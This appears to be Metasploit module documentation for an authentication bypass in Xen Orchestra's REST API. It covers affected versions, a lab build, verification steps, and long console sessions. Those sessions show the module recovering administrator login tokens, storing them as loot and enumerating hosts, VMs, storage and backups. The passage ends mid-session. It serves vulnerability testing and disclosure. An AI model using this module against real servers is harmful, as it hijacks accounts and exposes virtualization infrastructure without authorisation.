## Vulnerable Application

Xen Orchestra manages XCP-ng and XenServer infrastructure. CVE-2026-133469
allows an unauthenticated REST client to supply an object where the server
expects a login-token string. The resulting unfiltered lookup authenticates as
the owner of the first stored token, provided that token has not expired and
its owner still exists. The effective privileges depend on that account.

The module retrieves the selected account's existing login tokens, validates
them independently, reports successful credentials, and stores the validated
tokens as JSON loot. Inventory actions can reuse a recovered token or a supplied
token to enumerate objects visible to its owner. Every collection is saved as
JSON loot. Token recovery does not require a connected virtualization pool.

| Action | Result |
| --- | --- |
| `RECOVER_TOKENS` | Default action: recover and independently validate login tokens |
| `LIST_HOSTS` | Managed hosts, addresses, and pool membership |
| `LIST_POOLS` | Pools, master hosts, and default storage repositories |
| `LIST_VMS` | Virtual machines, power states, and pool membership |
| `LIST_STORAGE` | Storage repositories, types, sizes, and physical usage |
| `LIST_BACKUPS` | Backup repositories, configured jobs, and VM backup archives |

The issue was introduced by upstream commit
[`115bc8f`](https://github.com/vatesfr/xen-orchestra/commit/115bc8fa0a659c533cd7589ccda43e8a39294edb)
on June 7, 2022. The vendor lists Xen Orchestra releases before 6.9.2 and
6.10.1 as affected; the stable and latest fixes contain xo-server 5.211.2 and
5.213.1, respectively. See the
[vendor advisory](https://docs.vates.tech/security-advisories/advisories/2026/vates-sa-2026-062/)
and [upstream fix](https://github.com/vatesfr/xen-orchestra/pull/10748).
Older releases may lack the REST routes used by this module.

### Source lab

Use a Debian 12 amd64 VM with 4 CPUs, at least 6 GiB of RAM, and a 40 GiB disk.
Install a supported Node.js LTS release and Yarn Classic 1.22.22, then follow
the [upstream source-install prerequisites][source-install].
The following pins an unchanged, vulnerable xo-server 5.213.0 build:

```bash
git clone --no-checkout https://github.com/vatesfr/xen-orchestra.git /opt/xen-orchestra
git -C /opt/xen-orchestra checkout --detach 724402733b2381d93372db0183e21df9d2c457f7
cd /opt/xen-orchestra
yarn install --frozen-lockfile
NODE_OPTIONS=--max-old-space-size=4096 yarn turbo run build --filter='xo-server...' --concurrency=2
sudo install -d /etc/xo-server
sudo tee /etc/xo-server/config.toml >/dev/null <<'EOF'
[[http.listen]]
port = 8080
[redis]
uri = 'redis://127.0.0.1:6379/0'
EOF
sudo systemctl start redis-server
sudo node packages/xo-server/dist/cli.mjs
```

This builds the real server and its dependencies for REST testing. The web
interfaces are optional; use the upstream `yarn build` procedure if they are
needed. A new server creates the initial account `admin@admin.net` with password
`admin`. Create the prerequisite token through the normal REST API:

```bash
curl --fail-with-body --location -X POST -u admin@admin.net:admin \
  http://127.0.0.1:8080/rest/v0/users/me/authentication_tokens
```

For a patched comparison, build upstream commit
`50166fe3a49c02069d35ba9046ca4a1f77f4e11d` with the same procedure and Redis
database. Its package metadata still says 5.213.0 because the release-version
bump occurred later. Record the Git commit as well as the package version.

### Inventory data

Connect a real XCP-ng or XenServer pool through Xen Orchestra to populate the
host, pool, VM, and storage collections. Without a connected pool, these
collections legitimately return empty arrays.

For nonempty backup results in the standalone source lab, create a local
repository and an unscheduled metadata-backup job through the normal API:

```bash
sudo install -d /var/tmp/msf-xo-inventory-backup
python3 - <<'PY'
import base64, json, urllib.request

base = 'http://127.0.0.1:8080/rest/v0/'
headers = {
    'Authorization': 'Basic ' + base64.b64encode(b'admin@admin.net:admin').decode(),
    'Content-Type': 'application/json',
}
def post(path, data):
    request = urllib.request.Request(base + path, data=json.dumps(data).encode(), headers=headers, method='POST')
    with urllib.request.urlopen(request) as response:
        return json.load(response)

repository = post('backup-repositories', {
    'name': 'Metasploit inventory validation',
    'url': 'file:///var/tmp/msf-xo-inventory-backup',
})
job = post('backup-jobs', {
    'name': 'Metasploit inventory validation',
    'type': 'metadataBackup',
    'xoMetadata': True,
    'remotes': {'id': repository['id']},
    'settings': {},
    'schedules': {},
})
print('Repository:', repository['id'])
print('Job:', job['id'])
PY
```

Remove these test objects afterward with an authenticated
`DELETE /rest/v0/backup-jobs/<job-id>`, followed by
`POST /rest/v0/backup-repositories/<repository-id>/actions/forget?sync=true`.
The archive collection contains completed VM backups; creating a metadata job
alone does not populate it.

## Verification Steps

1. Start the vulnerable source lab and create a valid token as described above.
1. Start `msfconsole`.
1. Run `use auxiliary/gather/xen_orchestra_auth_bypass_cve_2026_133469`.
1. Set `RHOSTS` to the lab address, `RPORT` to `8080`, and `SSL` to `false`.
   Run `unset Proxies` when connecting directly to the lab or its forwarded port.
1. Run `check`. The result should be Vulnerable and include the number of disclosed tokens.
1. Run `run verbose=true`. The module should print independently validated tokens and a JSON loot path.
1. Run `creds` with a connected database. The recovered login token should appear with a successful login proof.
1. Repeat the run. It should succeed without creating or deleting application accounts or tokens.
1. Run `run action=LIST_HOSTS verbose=true`, then repeat for `LIST_POOLS`, `LIST_VMS`,
   `LIST_STORAGE`, and `LIST_BACKUPS`. Each action should recover a token and save the
   visible collections as JSON loot. An empty collection is valid when no objects exist.
1. Set `ACTION` to `LIST_BACKUPS` and set `TOKEN` to a recovered token. Run `check` and
   `run verbose=true`. The check should report Detected with successful token authentication;
   the action should list backup repositories, jobs, and archives without using the bypass.
1. Test a fresh server with no login tokens. The check should report that the empty-object token was rejected.
1. On a separate clean lab database, create a nonadministrator user and its token through the normal API.
   Recovery should identify permission `none`, and inventory should respect that user's access.
1. Create a token with `expiresIn` set to `60 seconds`. Recovery should work before expiry;
   after expiry, both recovery and reuse of that string token should be rejected.
1. Repeat against the official fix while retaining a valid token. The malformed cookie should be rejected;
   the legitimate string token should still work for the inventory actions.

## Options

### TOKEN

An existing Xen Orchestra login token for a `LIST_*` action. Leave it unset to
recover and validate tokens through CVE-2026-133469. When supplied, the module
authenticates the token independently and uses its owner's permissions. This
also works on a patched server while the token remains valid. `RECOVER_TOKENS`
always tests and uses the vulnerability, regardless of this option.

For example, after setting the connection options:

```text
set ACTION LIST_BACKUPS
set TOKEN <previously-recovered-token>
run verbose=true
```

## Scenarios

These console sessions used the direct QEMU-host forward `10.5.134.138:8080` with `Proxies` unset and verbose
output enabled. Reusable token values have been replaced with `<TOKEN>`.

### Vulnerable xo-server 5.213.0 on Debian 12

This run used upstream commit `724402733b2381d93372db0183e21df9d2c457f7` with one unexpired administrator
token. A real local backup repository and an unscheduled metadata-backup job were created using the setup
above. The lab had no connected Xen pool or completed VM backups. The run covers all six actions, both token
authentication paths, credential persistence, repeated execution, and invalid-token handling.

```text
msf > use auxiliary/gather/xen_orchestra_auth_bypass_cve_2026_133469
[*] Setting default action RECOVER_TOKENS - view all 6 actions with the show actions command
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RHOSTS 10.5.134.138
RHOSTS => 10.5.134.138
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RPORT 8080
RPORT => 8080
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set SSL false
[!] Changing the SSL option's value may require changing RPORT!
SSL => false
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset Proxies
Unsetting Proxies...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset TOKEN
Unsetting TOKEN...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set VERBOSE true
VERBOSE => true
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > show actions

Auxiliary actions:

       Name            Description
       ----            -----------
       LIST_BACKUPS    List backup repositories, jobs, and archives
       LIST_HOSTS      List managed hosts
       LIST_POOLS      List managed pools
       LIST_STORAGE    List storage repositories
       LIST_VMS        List virtual machines
   =>  RECOVER_TOKENS  Recover and validate login tokens


msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[+] 10.5.134.138:8080 - The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated admin token for admin@admin.net: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216195907_default_10.5.134.138_xen_orchestra.au_488816.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > creds -u admin@admin.net 10.5.134.138
Credentials
===========

id  host          origin          service          public           private                                      realm  private_type  JtR Format  cracked_password
--  ----          ------          -------          ------           -------                                      -----  ------------  ----------  ----------------
3   10.5.134.138  192.168.122.79  8080/tcp (http)  admin@admin.net  <TOKEN>         Password

msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run AutoCheck=false verbose=true
[*] Running module against 10.5.134.138
[!] AutoCheck is disabled, proceeding with exploitation
[+] Validated admin token for admin@admin.net: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216195907_default_10.5.134.138_xen_orchestra.au_990768.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_HOSTS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated admin token for admin@admin.net: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216195908_default_10.5.134.138_xen_orchestra.au_473775.json
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the hosts collection
[+] Saved 0 hosts object(s) to /tmp/msf-xo-config/loot/20261216195908_default_10.5.134.138_xen_orchestra.ho_945663.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_POOLS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated admin token for admin@admin.net: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216195908_default_10.5.134.138_xen_orchestra.au_267351.json
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the pools collection
[+] Saved 0 pools object(s) to /tmp/msf-xo-config/loot/20261216195908_default_10.5.134.138_xen_orchestra.po_308240.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_VMS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated admin token for admin@admin.net: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216195908_default_10.5.134.138_xen_orchestra.au_024335.json
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the vms collection
[+] Saved 0 vms object(s) to /tmp/msf-xo-config/loot/20261216195909_default_10.5.134.138_xen_orchestra.vm_569598.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_STORAGE verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated admin token for admin@admin.net: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216195909_default_10.5.134.138_xen_orchestra.au_884790.json
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the srs collection
[+] Saved 0 srs object(s) to /tmp/msf-xo-config/loot/20261216195909_default_10.5.134.138_xen_orchestra.sr_181295.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_BACKUPS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated admin token for admin@admin.net: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216195909_default_10.5.134.138_xen_orchestra.au_486778.json
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the backup-repositories collection
Xen Orchestra backup-repositories
=================================

ID                                    Name                             Enabled  URL
--                                    ----                             -------  ---
17512042-4787-44c2-9206-eee8c0be2730  Metasploit inventory validation  true     file:///var/tmp/msf-xo-inventory-backup

[+] Saved 1 backup-repositories object(s) to /tmp/msf-xo-config/loot/20261216195909_default_10.5.134.138_xen_orchestra.ba_987700.json
[*] Requesting the backup-jobs collection
Xen Orchestra backup-jobs
=========================

ID                                    Name                             Type            Mode
--                                    ----                             ----            ----
b63485d7-ee8c-4fdc-9572-7d1746bb2cb7  Metasploit inventory validation  metadataBackup

[+] Saved 1 backup-jobs object(s) to /tmp/msf-xo-config/loot/20261216195909_default_10.5.134.138_xen_orchestra.ba_178160.json
[*] Requesting the backup-archives collection
[+] Saved 0 backup-archives object(s) to /tmp/msf-xo-config/loot/20261216195909_default_10.5.134.138_xen_orchestra.ba_002752.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set ACTION LIST_HOSTS
ACTION => LIST_HOSTS
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set TOKEN <TOKEN>
TOKEN => <TOKEN>
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_HOSTS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the hosts collection
[+] Saved 0 hosts object(s) to /tmp/msf-xo-config/loot/20261216195910_default_10.5.134.138_xen_orchestra.ho_208537.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_POOLS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the pools collection
[+] Saved 0 pools object(s) to /tmp/msf-xo-config/loot/20261216195910_default_10.5.134.138_xen_orchestra.po_733002.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_VMS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the vms collection
[+] Saved 0 vms object(s) to /tmp/msf-xo-config/loot/20261216195910_default_10.5.134.138_xen_orchestra.vm_095931.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_STORAGE verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the srs collection
[+] Saved 0 srs object(s) to /tmp/msf-xo-config/loot/20261216195911_default_10.5.134.138_xen_orchestra.sr_900486.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_BACKUPS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the backup-repositories collection
Xen Orchestra backup-repositories
=================================

ID                                    Name                             Enabled  URL
--                                    ----                             -------  ---
17512042-4787-44c2-9206-eee8c0be2730  Metasploit inventory validation  true     file:///var/tmp/msf-xo-inventory-backup

[+] Saved 1 backup-repositories object(s) to /tmp/msf-xo-config/loot/20261216195911_default_10.5.134.138_xen_orchestra.ba_442203.json
[*] Requesting the backup-jobs collection
Xen Orchestra backup-jobs
=========================

ID                                    Name                             Type            Mode
--                                    ----                             ----            ----
b63485d7-ee8c-4fdc-9572-7d1746bb2cb7  Metasploit inventory validation  metadataBackup

[+] Saved 1 backup-jobs object(s) to /tmp/msf-xo-config/loot/20261216195911_default_10.5.134.138_xen_orchestra.ba_709856.json
[*] Requesting the backup-archives collection
[+] Saved 0 backup-archives object(s) to /tmp/msf-xo-config/loot/20261216195911_default_10.5.134.138_xen_orchestra.ba_841568.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_BACKUPS AutoCheck=false verbose=true
[*] Running module against 10.5.134.138
[!] AutoCheck is disabled, proceeding with exploitation
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the backup-repositories collection
Xen Orchestra backup-repositories
=================================

ID                                    Name                             Enabled  URL
--                                    ----                             -------  ---
17512042-4787-44c2-9206-eee8c0be2730  Metasploit inventory validation  true     file:///var/tmp/msf-xo-inventory-backup

[+] Saved 1 backup-repositories object(s) to /tmp/msf-xo-config/loot/20261216195911_default_10.5.134.138_xen_orchestra.ba_328951.json
[*] Requesting the backup-jobs collection
Xen Orchestra backup-jobs
=========================

ID                                    Name                             Type            Mode
--                                    ----                             ----            ----
b63485d7-ee8c-4fdc-9572-7d1746bb2cb7  Metasploit inventory validation  metadataBackup

[+] Saved 1 backup-jobs object(s) to /tmp/msf-xo-config/loot/20261216195911_default_10.5.134.138_xen_orchestra.ba_126665.json
[*] Requesting the backup-archives collection
[+] Saved 0 backup-archives object(s) to /tmp/msf-xo-config/loot/20261216195911_default_10.5.134.138_xen_orchestra.ba_545760.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set TOKEN invalid-full-test-token
TOKEN => invalid-full-test-token
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - Cannot reliably check exploitability. TOKEN did not authenticate a Xen Orchestra user (HTTP 401); unset TOKEN to test the vulnerability
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Auxiliary aborted due to failure: unknown: Cannot reliably check exploitability. TOKEN did not authenticate a Xen Orchestra user (HTTP 401); unset TOKEN to test the vulnerability "set ForceExploit true" to override check result.
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run AutoCheck=false verbose=true
[*] Running module against 10.5.134.138
[!] AutoCheck is disabled, proceeding with exploitation
[-] Auxiliary aborted due to failure: no-access: TOKEN did not authenticate a Xen Orchestra user (HTTP 401); unset TOKEN to test the vulnerability
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > exit -y
```

### Reusing a token on the official fixed revision

This run used upstream commit `50166fe3a49c02069d35ba9046ca4a1f77f4e11d` with the same application database,
administrator token, and backup test objects. Recovery was blocked, while the supplied token remained usable
for every inventory action. The package version still reported 5.213.0.

```text
msf > use auxiliary/gather/xen_orchestra_auth_bypass_cve_2026_133469
[*] Setting default action RECOVER_TOKENS - view all 6 actions with the show actions command
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RHOSTS 10.5.134.138
RHOSTS => 10.5.134.138
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RPORT 8080
RPORT => 8080
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set SSL false
[!] Changing the SSL option's value may require changing RPORT!
SSL => false
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset Proxies
Unsetting Proxies...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset TOKEN
Unsetting TOKEN...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set VERBOSE true
VERBOSE => true
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - The target is not exploitable. The empty-object token was rejected; the server may be patched or have no usable first token
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Auxiliary aborted due to failure: not-vulnerable: The target is not exploitable. The empty-object token was rejected; the server may be patched or have no usable first token "set ForceExploit true" to override check result.
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set ACTION LIST_BACKUPS
ACTION => LIST_BACKUPS
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set TOKEN <TOKEN>
TOKEN => <TOKEN>
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_HOSTS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the hosts collection
[+] Saved 0 hosts object(s) to /tmp/msf-xo-config/loot/20261216195934_default_10.5.134.138_xen_orchestra.ho_765335.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_POOLS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the pools collection
[+] Saved 0 pools object(s) to /tmp/msf-xo-config/loot/20261216195934_default_10.5.134.138_xen_orchestra.po_820107.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_VMS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the vms collection
[+] Saved 0 vms object(s) to /tmp/msf-xo-config/loot/20261216195934_default_10.5.134.138_xen_orchestra.vm_849992.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_STORAGE verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the srs collection
[+] Saved 0 srs object(s) to /tmp/msf-xo-config/loot/20261216195935_default_10.5.134.138_xen_orchestra.sr_044145.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_BACKUPS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the backup-repositories collection
Xen Orchestra backup-repositories
=================================

ID                                    Name                             Enabled  URL
--                                    ----                             -------  ---
17512042-4787-44c2-9206-eee8c0be2730  Metasploit inventory validation  true     file:///var/tmp/msf-xo-inventory-backup

[+] Saved 1 backup-repositories object(s) to /tmp/msf-xo-config/loot/20261216195935_default_10.5.134.138_xen_orchestra.ba_727931.json
[*] Requesting the backup-jobs collection
Xen Orchestra backup-jobs
=========================

ID                                    Name                             Type            Mode
--                                    ----                             ----            ----
b63485d7-ee8c-4fdc-9572-7d1746bb2cb7  Metasploit inventory validation  metadataBackup

[+] Saved 1 backup-jobs object(s) to /tmp/msf-xo-config/loot/20261216195935_default_10.5.134.138_xen_orchestra.ba_129218.json
[*] Requesting the backup-archives collection
[+] Saved 0 backup-archives object(s) to /tmp/msf-xo-config/loot/20261216195935_default_10.5.134.138_xen_orchestra.ba_468163.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_BACKUPS AutoCheck=false verbose=true
[*] Running module against 10.5.134.138
[!] AutoCheck is disabled, proceeding with exploitation
[+] Authenticated as admin@admin.net with permission admin
[*] Listing inventory as admin@admin.net (admin)
[*] Requesting the backup-repositories collection
Xen Orchestra backup-repositories
=================================

ID                                    Name                             Enabled  URL
--                                    ----                             -------  ---
17512042-4787-44c2-9206-eee8c0be2730  Metasploit inventory validation  true     file:///var/tmp/msf-xo-inventory-backup

[+] Saved 1 backup-repositories object(s) to /tmp/msf-xo-config/loot/20261216195935_default_10.5.134.138_xen_orchestra.ba_986713.json
[*] Requesting the backup-jobs collection
Xen Orchestra backup-jobs
=========================

ID                                    Name                             Type            Mode
--                                    ----                             ----            ----
b63485d7-ee8c-4fdc-9572-7d1746bb2cb7  Metasploit inventory validation  metadataBackup

[+] Saved 1 backup-jobs object(s) to /tmp/msf-xo-config/loot/20261216195936_default_10.5.134.138_xen_orchestra.ba_599663.json
[*] Requesting the backup-archives collection
[+] Saved 0 backup-archives object(s) to /tmp/msf-xo-config/loot/20261216195936_default_10.5.134.138_xen_orchestra.ba_934827.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set ACTION RECOVER_TOKENS
ACTION => RECOVER_TOKENS
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - The target is not exploitable. The empty-object token was rejected; the server may be patched or have no usable first token
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Auxiliary aborted due to failure: not-vulnerable: The target is not exploitable. The empty-object token was rejected; the server may be patched or have no usable first token "set ForceExploit true" to override check result.
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > exit -y
```

### Fresh server without login tokens

The unchanged vulnerable build was started with a separate, previously empty Redis database. Xen Orchestra
created its normal initial administrator account, but no login token had been issued.

```text
msf > use auxiliary/gather/xen_orchestra_auth_bypass_cve_2026_133469
[*] Setting default action RECOVER_TOKENS - view all 6 actions with the show actions command
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RHOSTS 10.5.134.138
RHOSTS => 10.5.134.138
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RPORT 8080
RPORT => 8080
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set SSL false
[!] Changing the SSL option's value may require changing RPORT!
SSL => false
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset Proxies
Unsetting Proxies...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset TOKEN
Unsetting TOKEN...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set VERBOSE true
VERBOSE => true
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - The target is not exploitable. The empty-object token was rejected; the server may be patched or have no usable first token
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Auxiliary aborted due to failure: not-vulnerable: The target is not exploitable. The empty-object token was rejected; the server may be patched or have no usable first token "set ForceExploit true" to override check result.
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > exit -y
```

### Nonadministrator token

A test account with permission `none` and one login token was created through the normal application APIs in
the isolated database. The account had no inventory privileges. The run exercises token recovery and all five
inventory actions with both recovered and supplied tokens.

```text
msf > use auxiliary/gather/xen_orchestra_auth_bypass_cve_2026_133469
[*] Setting default action RECOVER_TOKENS - view all 6 actions with the show actions command
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RHOSTS 10.5.134.138
RHOSTS => 10.5.134.138
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RPORT 8080
RPORT => 8080
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set SSL false
[!] Changing the SSL option's value may require changing RPORT!
SSL => false
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset Proxies
Unsetting Proxies...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset TOKEN
Unsetting TOKEN...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set VERBOSE true
VERBOSE => true
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[+] 10.5.134.138:8080 - The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
